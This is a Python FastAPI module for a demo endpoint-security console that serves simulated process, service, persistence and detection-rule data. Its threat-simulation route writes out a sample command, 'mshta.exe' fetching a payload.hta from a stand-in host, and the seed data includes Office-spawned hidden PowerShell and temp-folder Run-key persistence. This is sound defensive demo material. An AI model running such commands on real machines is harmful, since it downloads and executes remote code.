"""In-memory endpoint-governance API used by the existing THRYVEX console.

The existing HTML/CSS interface is intentionally untouched. These routes expose
the five operational modules for a future UI binding while preserving the current
THRYVEX sign-in/session flow.
"""
from __future__ import annotations

import hashlib
import json
import random
import secrets
import time
from datetime import datetime, timezone
from typing import Any

import httpx
from fastapi import APIRouter, HTTPException, Request
from sqlalchemy import select

from .database import SessionLocal
from .models import User

router = APIRouter(prefix="/api/governance", tags=["endpoint-governance"])

PRIMARY_ADMIN = "admin@sentinelproc.local"
DEMO_ENDPOINTS = ["DESKTOP-SOC01", "SRV-FINANCE-02", "LAPTOP-EXEC-07"]

OPERATORS: dict[str, dict[str, str]] = {
    PRIMARY_ADMIN: {"name": "Sentinel Administrator", "role": "admin"},
    "analyst@sentinelproc.local": {"name": "Security Analyst", "role": "analyst"},
}
PROCESS_ROWS: list[dict[str, Any]] = [
    {"pid": 4120, "parent": "winword.exe", "name": "powershell.exe", "cmd": "powershell.exe -NoProfile -WindowStyle Hidden", "user": "SYSTEM", "sha256": hashlib.sha256(b"demo-powershell").hexdigest(), "sockets": ["10.0.0.14:51522 -> 198.51.100.24:443"], "threat": "high", "rule": "R-01"},
    {"pid": 1880, "parent": "services.exe", "name": "UnknownServiceXYZ.exe", "cmd": "C:\\ProgramData\\UnknownServiceXYZ.exe", "user": "SYSTEM", "sha256": hashlib.sha256(b"demo-unknown-service").hexdigest(), "sockets": [], "threat": "high", "rule": "R-03"},
    {"pid": 920, "parent": "services.exe", "name": "svchost.exe", "cmd": "C:\\Windows\\System32\\svchost.exe -k netsvcs", "user": "SYSTEM", "sha256": hashlib.sha256(b"demo-svchost").hexdigest(), "sockets": [], "threat": "clean", "rule": None},
    {"pid": 1440, "parent": "services.exe", "name": "MsMpEng.exe", "cmd": "C:\\Program Files\\Windows Defender\\MsMpEng.exe", "user": "SYSTEM", "sha256": hashlib.sha256(b"demo-defender").hexdigest(), "sockets": [], "threat": "clean", "rule": None},
    {"pid": 2204, "parent": "userinit.exe", "name": "explorer.exe", "cmd": "C:\\Windows\\explorer.exe", "user": "operator", "sha256": hashlib.sha256(b"demo-explorer").hexdigest(), "sockets": [], "threat": "clean", "rule": None},
]
SERVICE_ROWS: list[dict[str, Any]] = [
    {"name": "WinDefend", "display_name": "Microsoft Defender Antivirus", "status": "running", "binary_path": "C:\\Program Files\\Windows Defender\\MsMpEng.exe", "flagged": False},
    {"name": "EventLog", "display_name": "Windows Event Log", "status": "running", "binary_path": "C:\\Windows\\System32\\svchost.exe -k LocalService", "flagged": False},
    {"name": "CustomBackupAgent", "display_name": "Custom Backup Agent", "status": "running", "binary_path": "C:\\Program Files\\Backup Agent\\agent.exe -service", "flagged": True},
    {"name": "Spooler", "display_name": "Print Spooler", "status": "running", "binary_path": "C:\\Windows\\System32\\spoolsv.exe", "flagged": False},
]
STARTUP_ROWS: list[dict[str, Any]] = [
    {"name": "SecurityHealth", "location": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "status": "verified", "command": "SecurityHealthSystray.exe"},
    {"name": "OneDrive", "location": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "status": "verified", "command": "OneDrive.exe /background"},
    {"name": "TelemetryHelperSync", "location": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "status": "temp_persistence", "command": "%TEMP%\\TelemetryHelper.exe"},
]
RULE_ROWS: list[dict[str, Any]] = [
    {"id": "R-01", "name": "Office spawning script engine", "description": "Office applications should not launch PowerShell or other script engines.", "enabled": True},
    {"id": "R-02", "name": "Unquoted service binary path", "description": "Detect service executable paths containing spaces without quoting.", "enabled": True},
    {"id": "R-03", "name": "Public/temp service execution", "description": "Flag service binaries executing from writable public or temporary locations.", "enabled": True},
    {"id": "R-04", "name": "Suspicious Run/RunOnce entry", "description": "Flag persistence entries pointing to temporary or user-writable paths.", "enabled": True},
]
AUDIT_EVENTS: list[dict[str, str]] = []
CURRENT_ENDPOINT = DEMO_ENDPOINTS[0]
_started = time.monotonic()


def _stamp() -> str:
    return datetime.now(timezone.utc).astimezone().strftime("%H:%M:%S")


def _audit(message: str, actor: str = "system") -> None:
    AUDIT_EVENTS.insert(0, {"time": _stamp(), "message": message, "actor": actor})
    del AUDIT_EVENTS[100:]


def _operator(request: Request) -> dict[str, str]:
    uid = request.session.get("uid")
    if not uid:
        raise HTTPException(401, "Sign in required")
    with SessionLocal() as db:
        user = db.get(User, uid)
        if user is None:
            raise HTTPException(401, "Session operator not found")
        email = user.email.lower()
        known = OPERATORS.get(email)
        role = known["role"] if known else "analyst"
        name = known["name"] if known else (user.display_name or email.split("@")[0])
        return {"email": email, "name": name, "role": role}


def _admin(request: Request) -> dict[str, str]:
    actor = _operator(request)
    if actor["role"] != "admin":
        raise HTTPException(403, "Administrator role required")
    return actor


def _threat_count() -> int:
    enabled = {r["id"] for r in RULE_ROWS if r["enabled"]}
    threats = sum(1 for p in PROCESS_ROWS if p["threat"] != "clean" and p["rule"] in enabled)
    if "R-02" in enabled:
        threats += sum(1 for service in SERVICE_ROWS if service["flagged"] and service["status"] == "running")
    if "R-04" in enabled:
        threats += sum(1 for startup in STARTUP_ROWS if startup["status"] == "temp_persistence")
    return threats


def _posture() -> int:
    return max(45, 100 - _threat_count() * 9)


@router.post("/session")
def start_operator_session(request: Request):
    actor = _operator(request)
    if not request.session.get("governance_audited"):
        _audit(f"Operator session opened: {actor['name']}", actor["email"])
        request.session["governance_audited"] = True
    return {"operator": actor, "session_active": True}


@router.get("/bootstrap")
def bootstrap(request: Request):
    actor = _operator(request)
    enabled = {r["id"] for r in RULE_ROWS if r["enabled"]}
    active = [p for p in PROCESS_ROWS if p["threat"] != "clean" and p["rule"] in enabled]
    with SessionLocal() as db:
        users = db.scalars(select(User).order_by(User.id.asc())).all()
        operators = []
        for user in users:
            email = user.email.lower()
            role = OPERATORS.get(email, {}).get("role", "analyst")
            operators.append({"email": email, "name": user.display_name or email.split("@")[0], "role": role})
    known_emails = {item["email"] for item in operators}
    for email, profile in OPERATORS.items():
        if email not in known_emails:
            operators.append({"email": email, "name": profile["name"], "role": profile["role"], "account_status": "not_registered"})
    return {
        "operator": actor,
        "endpoint": request.session.get("current_endpoint", CURRENT_ENDPOINT),
        "endpoints": DEMO_ENDPOINTS,
        "modules": ["overview", "processes", "services", "rules", "governance"],
        "overview": {
            "total_processes": len(PROCESS_ROWS),
            "active_anomalies": _threat_count(),
            "total_services": len(SERVICE_ROWS),
            "posture_score": _posture(),
        },
        "processes": PROCESS_ROWS,
        "services": SERVICE_ROWS,
        "startup_keys": STARTUP_ROWS,
        "rules": RULE_ROWS,
        "operators": operators,
        "audit_events": AUDIT_EVENTS[:30],
    }


@router.get("/processes")
def processes(request: Request, q: str = ""):
    _operator(request)
    needle = q.strip().lower()
    rows = PROCESS_ROWS
    if needle:
        rows = [p for p in rows if needle in str(p["pid"]).lower() or needle in p["name"].lower() or needle in p["parent"].lower()]
    return rows


@router.get("/processes/{pid}")
def process_detail(pid: int, request: Request):
    _operator(request)
    row = next((p for p in PROCESS_ROWS if p["pid"] == pid), None)
    if row is None:
        raise HTTPException(404, "Process not found")
    return row


@router.post("/processes/{pid}/terminate")
def terminate_process(pid: int, request: Request):
    actor = _admin(request)
    row = next((p for p in PROCESS_ROWS if p["pid"] == pid), None)
    if row is None:
        raise HTTPException(404, "Process not found")
    if row["name"].lower() in {"winlogon.exe", "csrss.exe", "lsass.exe"}:
        raise HTTPException(409, "Critical operating-system processes cannot be terminated through this demo API")
    PROCESS_ROWS.remove(row)
    _audit(f"Process {row['name']} (PID {pid}) removed from simulated endpoint telemetry", actor["email"])
    return {"terminated": True, "pid": pid, "overview": _overview_data()}


def _overview_data() -> dict[str, int]:
    enabled = {r["id"] for r in RULE_ROWS if r["enabled"]}
    return {
        "total_processes": len(PROCESS_ROWS),
        "active_anomalies": _threat_count(),
        "total_services": len(SERVICE_ROWS),
        "posture_score": _posture(),
    }


@router.post("/simulate")
def simulate_threat(request: Request):
    actor = _operator(request)
    pid = random.randint(5000, 65000)
    while any(p["pid"] == pid for p in PROCESS_ROWS):
        pid = random.randint(5000, 65000)
    row = {
        "pid": pid, "parent": "excel.exe", "name": "mshta.exe",
        "cmd": "mshta.exe https://example.invalid/payload.hta",
        "user": actor["name"], "sha256": hashlib.sha256(secrets.token_bytes(32)).hexdigest(),
        "sockets": ["simulated outbound connection · example.invalid"], "threat": "high", "rule": "R-01",
    }
    PROCESS_ROWS.insert(0, row)
    _audit(f"Threat simulation added excel.exe → mshta.exe (PID {pid})", actor["email"])
    return {"process": row, "overview": _overview_data()}


@router.get("/services")
def services(request: Request):
    _operator(request)
    return {"services": SERVICE_ROWS, "startup_keys": STARTUP_ROWS}


@router.patch("/services/{service_name}")
async def toggle_service(service_name: str, request: Request):
    actor = _operator(request)
    data = await request.json()
    desired = str(data.get("status", "")).lower()
    if desired not in {"running", "stopped"}:
        raise HTTPException(400, "status must be running or stopped")
    row = next((s for s in SERVICE_ROWS if s["name"].lower() == service_name.lower()), None)
    if row is None:
        raise HTTPException(404, "Service not found")
    row["status"] = desired
    _audit(f"Service {row['name']} set to {desired}", actor["email"])
    return row


@router.get("/rules")
def rules(request: Request):
    _operator(request)
    return RULE_ROWS


@router.patch("/rules/{rule_id}")
async def toggle_rule(rule_id: str, request: Request):
    actor = _operator(request)
    data = await request.json()
    row = next((r for r in RULE_ROWS if r["id"] == rule_id.upper()), None)
    if row is None:
        raise HTTPException(404, "Rule not found")
    if not isinstance(data.get("enabled"), bool):
        raise HTTPException(400, "enabled must be a boolean")
    row["enabled"] = data["enabled"]
    _audit(f"Detection rule {row['id']} {'enabled' if row['enabled'] else 'disabled'}", actor["email"])
    return {"rule": row, "overview": _overview_data()}


@router.get("/operators")
def operators(request: Request):
    _operator(request)
    with SessionLocal() as db:
        users = db.scalars(select(User).order_by(User.id.asc())).all()
        return [{"email": u.email, "name": u.display_name or u.email.split("@")[0],
                 "role": OPERATORS.get(u.email.lower(), {}).get("role", "analyst")} for u in users]


@router.patch("/operators/role")
async def change_operator_role(request: Request):
    actor = _admin(request)
    data = await request.json()
    email = str(data.get("email", "")).strip().lower()
    role = str(data.get("role", "")).lower()
    if role not in {"admin", "analyst"}:
        raise HTTPException(400, "role must be admin or analyst")
    if email == PRIMARY_ADMIN:
        raise HTTPException(409, "The primary administrator role cannot be changed")
    with SessionLocal() as db:
        user = db.scalar(select(User).where(User.email == email))
        if user is None:
            raise HTTPException(404, "Operator not found")
        OPERATORS[email] = {"name": user.display_name or email.split("@")[0], "role": role}
    _audit(f"Operator role changed: {email} → {role}", actor["email"])
    return {"email": email, "role": role}


@router.get("/audit")
def audit(request: Request, limit: int = 50):
    _operator(request)
    if not 1 <= limit <= 100:
        raise HTTPException(400, "limit must be between 1 and 100")
    return AUDIT_EVENTS[:limit]


@router.get("/export")
def export_state(request: Request):
    actor = _operator(request)
    return {
        "exported_at": datetime.now(timezone.utc).isoformat(),
        "operator": actor,
        "endpoint": request.session.get("current_endpoint", CURRENT_ENDPOINT),
        "processes": PROCESS_ROWS,
        "services": SERVICE_ROWS,
        "startup_keys": STARTUP_ROWS,
        "rules": RULE_ROWS,
        "audit_events": AUDIT_EVENTS,
    }


@router.post("/endpoint")
async def select_endpoint(request: Request):
    _operator(request)
    data = await request.json()
    endpoint = str(data.get("endpoint", ""))
    if endpoint not in DEMO_ENDPOINTS:
        raise HTTPException(400, "Unknown endpoint")
    request.session["current_endpoint"] = endpoint
    return {"endpoint": endpoint}


@router.get("/agent-health")
async def local_agent_health(request: Request):
    _operator(request)
    try:
        async with httpx.AsyncClient(timeout=1.5) as client:
            response = await client.get("http://127.0.0.1:8787/api/health")
            response.raise_for_status()
            return {"connected": True, "source": "local-agent", "health": response.json()}
    except (httpx.HTTPError, ValueError):
        return {"connected": False, "source": "embedded-telemetry", "message": "Local agent unavailable; embedded demo telemetry remains active."}
